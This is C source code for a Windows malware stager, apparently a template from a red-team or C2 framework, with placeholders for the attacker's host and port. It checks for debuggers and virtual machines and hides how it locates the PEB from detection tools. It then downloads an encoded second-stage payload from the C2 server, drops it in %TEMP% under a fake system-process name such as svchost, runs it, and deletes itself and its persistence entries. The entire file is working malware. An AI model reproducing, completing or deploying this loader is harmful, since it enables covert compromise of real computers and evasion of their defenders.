#include <windows.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <process.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "crypt32.lib")

// === CONFIGURATION ===
#define C2_URL "http://{lhost}:{lport}/s/beacon_windows.enc"
#define C2_HOST_A "{lhost}"
#define C2_PORT {lport}
#define C2_PATH L"/s/beacon_windows.enc"
#define XOR_KEY 0x33
#define MAX_PAYLOAD_SIZE (1024 * 1024 * 64)  // 64 MB
#define STAGE_SHA256 "{stage_sha256}"

// === STRUCTURES AND HELLGATE (for analysis evasion only) ===
typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef struct _LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

typedef struct _PEB_LDR_DATA {
    DWORD Length;
    DWORD Initialized;
    PVOID SsHandle;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA, *PPEB_LDR_DATA;

typedef struct _PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    PPEB_LDR_DATA Ldr;
} PEB, *PPEB;

void selfDestruct();

void selfDestruct() {
    
    char exePath[MAX_PATH];
    if (!GetModuleFileNameA(NULL, exePath, MAX_PATH)) {
        return;
    }
    
    // Eliminar del registro
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, 
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueA(hKey, "SystemMaintenance");
        RegCloseKey(hKey);
    }
    
    // Eliminar tarea programada
    system("schtasks /delete /tn \"SystemMaintenanceTask\" /f > nul 2>&1");
    
    // Preparar comando PowerShell robusto, ESCAPADO PARA BASH
    char cmd[2048];
    snprintf(cmd, sizeof(cmd),
        "cmd.exe /c "
        "timeout /t 3 > nul & "
        "powershell -Command \""
            "$ErrorActionPreference='SilentlyContinue'; "
            "for($i=0; $i -lt 5; $i++){ "
                "Start-Sleep -Seconds 2; "
                "try{ Remove-Item -Force -Path '%s' -ErrorAction Stop; exit } catch{} "
            "}; "
            "Remove-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'SystemMaintenance' -ErrorAction SilentlyContinue"
        "\" > nul 2>&1",
        exePath);
    
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, 
                      CREATE_NO_WINDOW | DETACHED_PROCESS,
                      NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    
    
    ExitProcess(0);
}

/* LZ GS-free PEB discovery (RDGSBASE first, stack-fingerprint walk fallback).
   Avoids the deterministic `mov gs:[0x60]` PEB bootstrap signature. */
__attribute__((used)) static const char LZ_PEB_MARKER[] = "LZ_PEB_RDGSBASE";
#ifndef PF_RDWRFSGSBASE_AVAILABLE
#define PF_RDWRFSGSBASE_AVAILABLE 34
#endif
static int lz_range_readable(const void* addr, size_t size) {
    ULONG_PTR p = (ULONG_PTR)addr;
    while (size) {
        MEMORY_BASIC_INFORMATION mbi;
        if (VirtualQuery((void*)p, &mbi, sizeof(mbi)) == 0) return 0;
        if (mbi.State != MEM_COMMIT) return 0;
        if (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) return 0;
        ULONG_PTR end = (ULONG_PTR)mbi.BaseAddress + mbi.RegionSize;
        if (end <= p) return 0;
        size_t avail = (size_t)(end - p);
        if (avail >= size) return 1;
        size -= avail;
        p = end;
    }
    return 1;
}
static void* lz_find_peb_gs_free(void) {
#ifdef _WIN64
    if (IsProcessorFeaturePresent(PF_RDWRFSGSBASE_AVAILABLE)) {
        void* teb = NULL;
        __asm__ __volatile__("rdgsbase %0" : "=r"(teb));
        if (teb) {
            void* peb = *(void**)((char*)teb + 0x60);
            if (peb) return peb;
        }
    }
    ULONG_PTR rsp = 0;
    __asm__ __volatile__("movq %%rsp, %0" : "=r"(rsp));
    ULONG_PTR page = rsp & ~(ULONG_PTR)0xFFF;
    ULONG_PTR floor_addr = 0x10000;
    ULONG_PTR lowest = page > (ULONG_PTR)0x4000000 ? page - (ULONG_PTR)0x4000000 : floor_addr;
    while (page >= lowest && page >= floor_addr) {
        MEMORY_BASIC_INFORMATION mbi;
        if (VirtualQuery((void*)page, &mbi, sizeof(mbi)) == 0) break;
        if (mbi.State != MEM_COMMIT || (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD))) {
            ULONG_PTR base = (ULONG_PTR)mbi.BaseAddress;
            ULONG_PTR next = base > page ? page - 0x1000 : base - 0x1000;
            if (next >= page) break;
            page = next;
            continue;
        }
        if (lz_range_readable((void*)page, 0x68)) {
            ULONG_PTR stack_base = *(ULONG_PTR*)(page + 0x08);
            ULONG_PTR stack_limit = *(ULONG_PTR*)(page + 0x10);
            ULONG_PTR self = *(ULONG_PTR*)(page + 0x30);
            ULONG_PTR span = stack_base - stack_limit;
            if (self == page && stack_limit < rsp && rsp <= stack_base && span >= 0x1000 && span <= 0x4000000) {
                ULONG_PTR peb = *(ULONG_PTR*)(page + 0x60);
                if (peb && (peb & 0xFFF) == 0 && lz_range_readable((void*)peb, 0x18)) {
                    ULONG_PTR image = *(ULONG_PTR*)(peb + 0x10);
                    if (image && lz_range_readable((void*)image, 2) &&
                        ((unsigned char*)image)[0] == 'M' && ((unsigned char*)image)[1] == 'Z') {
                        return (void*)peb;
                    }
                }
            }
        }
        page -= 0x1000;
    }
    return NULL;
#else
    void* peb = NULL;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(peb));
    return peb;
#endif
}

HMODULE GetNtdllBase() {
    PEB* peb = (PEB*)lz_find_peb_gs_free();

    if (!peb || !peb->Ldr) return NULL;

    LIST_ENTRY* list = peb->Ldr->InMemoryOrderModuleList.Flink;
    LIST_ENTRY* head = list;

    do {
        LDR_DATA_TABLE_ENTRY* entry = (LDR_DATA_TABLE_ENTRY*)((BYTE*)list - 0x10);
        if (entry->BaseDllName.Length == 20 && entry->BaseDllName.Buffer) {
            if (entry->BaseDllName.Buffer[0] == L'n' &&
                entry->BaseDllName.Buffer[1] == L't' &&
                entry->BaseDllName.Buffer[2] == L'd' &&
                entry->BaseDllName.Buffer[3] == L'l' &&
                entry->BaseDllName.Buffer[4] == L'l' &&
                entry->BaseDllName.Buffer[5] == L'.' &&
                entry->BaseDllName.Buffer[6] == L'd' &&
                entry->BaseDllName.Buffer[7] == L'l' &&
                entry->BaseDllName.Buffer[8] == L'l') {
                return (HMODULE)entry->DllBase;
            }
        }
        list = list->Flink;
    } while (list != head);

    return GetModuleHandleA("ntdll.dll");
}

// === ANTI-ANALYSIS (runtime-configurable) ===
// Compile-time defaults come from the build (AA_* env at gen_beacon time,
// sourced from payload.json anti_analysis); each check can be toggled at
// runtime per-run with the same-named environment variable set to 1.
// Example: set AA_SKIP_BIOS=1&& stub.exe  (skips only the BIOS vendor check)
#define AA_SKIP_DEBUGGER 0
#define AA_SKIP_BIOS 0
#define AA_SKIP_UPTIME 0
#define AA_SKIP_RAM 0
#define AA_JITTER_SLEEP 0
static const char* AA_BIOS_TOKENS[] = { "VMWARE","VBOX","XEN","QEMU","INNOTEK", NULL };

static int aa_flag(const char* name, int deflt) {
    char buf[8] = {0};
    DWORD n = sizeof(buf);
    if (RegGetValueA(HKEY_CURRENT_USER, "Environment", name, RRF_RT_REG_SZ, NULL, buf, &n) == ERROR_SUCCESS
        || GetEnvironmentVariableA(name, buf, sizeof(buf)) > 0) {
        return buf[0] == '1';
    }
    return deflt;
}

BOOL anti_analysis() {
    if (!aa_flag("AA_SKIP_DEBUGGER", AA_SKIP_DEBUGGER) && IsDebuggerPresent()) return TRUE;

#ifdef LZ_ALLOW_VM
    // Compile-time escape hatch for lab VM builds only: no env/registry
    // knob ships in engagement binaries.
    return FALSE;
#endif

    if (!aa_flag("AA_SKIP_BIOS", AA_SKIP_BIOS)) {
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            char buffer[256];
            DWORD size = sizeof(buffer);
            if (RegQueryValueExA(hKey, "SystemBiosVersion", NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
                for (int i = 0; AA_BIOS_TOKENS[i]; i++) {
                    if (strstr(buffer, AA_BIOS_TOKENS[i])) {
                        RegCloseKey(hKey);
                        return TRUE;
                    }
                }
            }
            RegCloseKey(hKey);
        }
    }

    if (!aa_flag("AA_SKIP_UPTIME", AA_SKIP_UPTIME) && GetTickCount() < 60000) return TRUE;

    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    if (!aa_flag("AA_SKIP_RAM", AA_SKIP_RAM) && GlobalMemoryStatusEx(&mem) && mem.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return TRUE;

    return FALSE;
}

// === XOR + BASE64 ===
void xor_data(unsigned char* data, size_t len) {
    for (size_t i = 0; i < len; i++) {
        data[i] ^= XOR_KEY;
    }
}

static BOOL verify_stage_sha256(const unsigned char* data, size_t len) {
    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    unsigned char digest[32];
    DWORD digest_len = sizeof(digest);
    if (!CryptAcquireContextW(&hProv, NULL, MS_DEF_PROV_W, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) return FALSE;
    BOOL ok = CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash)
              && CryptHashData(hHash, data, (DWORD)len, 0)
              && CryptGetHashParam(hHash, HP_HASHVAL, digest, &digest_len, 0);
    if (hHash) CryptDestroyHash(hHash);
    if (hProv) CryptReleaseContext(hProv, 0);
    if (!ok || digest_len != sizeof(digest)) return FALSE;
    const char* expected = STAGE_SHA256;
    if (lstrlenA(expected) != 64) return FALSE;
    for (int i = 0; i < 32; i++) {
        char hi = expected[i * 2], lo = expected[i * 2 + 1];
        char hex_hi = (digest[i] >> 4) < 10 ? '0' + (digest[i] >> 4) : 'a' + (digest[i] >> 4) - 10;
        char hex_lo = (digest[i] & 0xF) < 10 ? '0' + (digest[i] & 0xF) : 'a' + (digest[i] & 0xF) - 10;
        if ((hi >= 'A' && hi <= 'F' ? hi - 'A' + 'a' : hi) != hex_hi) return FALSE;
        if ((lo >= 'A' && lo <= 'F' ? lo - 'A' + 'a' : lo) != hex_lo) return FALSE;
    }
    return TRUE;
}

BOOL base64_decode(LPCSTR input, DWORD input_len, BYTE** output, DWORD* output_len) {
    *output_len = 0;
    if (!CryptStringToBinaryA(input, input_len, CRYPT_STRING_BASE64, NULL, output_len, NULL, NULL)) return FALSE;
    *output = (BYTE*)HeapAlloc(GetProcessHeap(), 0, *output_len);
    return *output && CryptStringToBinaryA(input, input_len, CRYPT_STRING_BASE64, *output, output_len, NULL, NULL);
}

// === DESCARGA ===
// WinHttp (not WinInet): WinInet is unsupported in session 0 services
// (WinRM, scheduled tasks) and silently fails there. Session 0 safe.
HGLOBAL download_payload() {
#if AA_JITTER_SLEEP > 0
    // Pre-fetch jitter is off by default: a sleeping stub before the stage
    // fetch is a free kill window for endpoint engines. Set
    // anti_analysis.pre_stage_jitter_sec in payload.json to re-enable.
    Sleep(AA_JITTER_SLEEP * 1000);
#endif
    wchar_t whost[256];
    size_t hostLen = strlen(C2_HOST_A);
    if (hostLen >= sizeof(whost) / sizeof(wchar_t)) return NULL;
    mbstowcs(whost, C2_HOST_A, hostLen);
    whost[hostLen] = 0;

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return NULL;

    HINTERNET hConnect = WinHttpConnect(hSession, whost, (USHORT)C2_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return NULL; }

    DWORD flags = (C2_PORT == 443) ? WINHTTP_FLAG_SECURE : 0;
#ifdef LZ_LAB_INSECURE_TLS
    DWORD sec_protocols = WINHTTP_FLAG_SECURE_PROTOCOL_TLS1_2;
    WinHttpSetOption(hSession, WINHTTP_OPTION_SECURE_PROTOCOLS, &sec_protocols, sizeof(sec_protocols));
#endif
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", C2_PATH, NULL,
                                            WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return NULL; }
#ifdef LZ_LAB_INSECURE_TLS
    if (flags) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                          SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, sizeof(sec_flags));
    }
#endif
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }
    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }

    char* buffer = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_PAYLOAD_SIZE);
    if (!buffer) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }

    DWORD total = 0;
    DWORD dwSize = 0;
    while (WinHttpQueryDataAvailable(hRequest, &dwSize) && dwSize > 0) {
        if (total + dwSize >= MAX_PAYLOAD_SIZE) break;
        DWORD dwRead = 0;
        if (!WinHttpReadData(hRequest, buffer + total, dwSize, &dwRead) || dwRead == 0) break;
        total += dwRead;
        dwSize = 0;
    }
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    if (total == 0) {
        HeapFree(GetProcessHeap(), 0, buffer);
        return NULL;
    }

    HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, total);
    if (hMem) {
        void* pMem = GlobalLock(hMem);
        if (pMem) {
            memcpy(pMem, buffer, total);
            GlobalUnlock(hMem);
        }
    }
    HeapFree(GetProcessHeap(), 0, buffer);
    return hMem;
}


// === MAIN ===
int main() {
    srand(GetTickCount());

    // Anti-analysis
    if (anti_analysis()) return 1;

    // Descargar
    HGLOBAL hPayload = download_payload();
    if (!hPayload) return 1;

    DWORD raw_len;
    BYTE* raw_payload = NULL;
    char* base64_data = (char*)GlobalLock(hPayload);
    if (!base64_decode(base64_data, GlobalSize(hPayload), &raw_payload, &raw_len)) {
        GlobalUnlock(hPayload);
        GlobalFree(hPayload);
        return 1;
    }
    GlobalUnlock(hPayload);
    GlobalFree(hPayload);

    xor_data(raw_payload, raw_len);

    if (!verify_stage_sha256(raw_payload, raw_len)) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    // Obtener %TEMP%
    char temp_path[MAX_PATH];
    if (!GetTempPathA(MAX_PATH, temp_path)) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    // More realistic random name
    char target_path[MAX_PATH];
    const char* prefixes[] = { "svchost", "dllhost", "msiexec", "wmiprvse", "spoolsv" };
    sprintf(target_path, "%s%s.exe", temp_path, prefixes[rand() % 5]);

    // Escribir archivo - SIN DELETE_ON_CLOSE
    HANDLE hFile = CreateFileA(target_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    DWORD written;
    BOOL success = WriteFile(hFile, raw_payload, raw_len, &written, NULL);
    CloseHandle(hFile);

    // Free payload AFTER writing
    HeapFree(GetProcessHeap(), 0, raw_payload);


    // Ejecutar
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);

    BOOL exec_ok = FALSE;
    DWORD spawn_flags = CREATE_BREAKAWAY_FROM_JOB | DETACHED_PROCESS;
    BOOL spawned = CreateProcessA(target_path, NULL, NULL, NULL, FALSE, spawn_flags, NULL, NULL, &si, &pi);
    if (!spawned) {
        spawned = CreateProcessA(target_path, NULL, NULL, NULL, FALSE, DETACHED_PROCESS, NULL, NULL, &si, &pi);
    }
    if (!spawned) {
        spawned = CreateProcessA(target_path, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }
    if (spawned) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        Sleep(2000);
        exec_ok = TRUE;
    }
    Sleep(3000); 
    selfDestruct();
    return exec_ok ? 0 : 1;
}
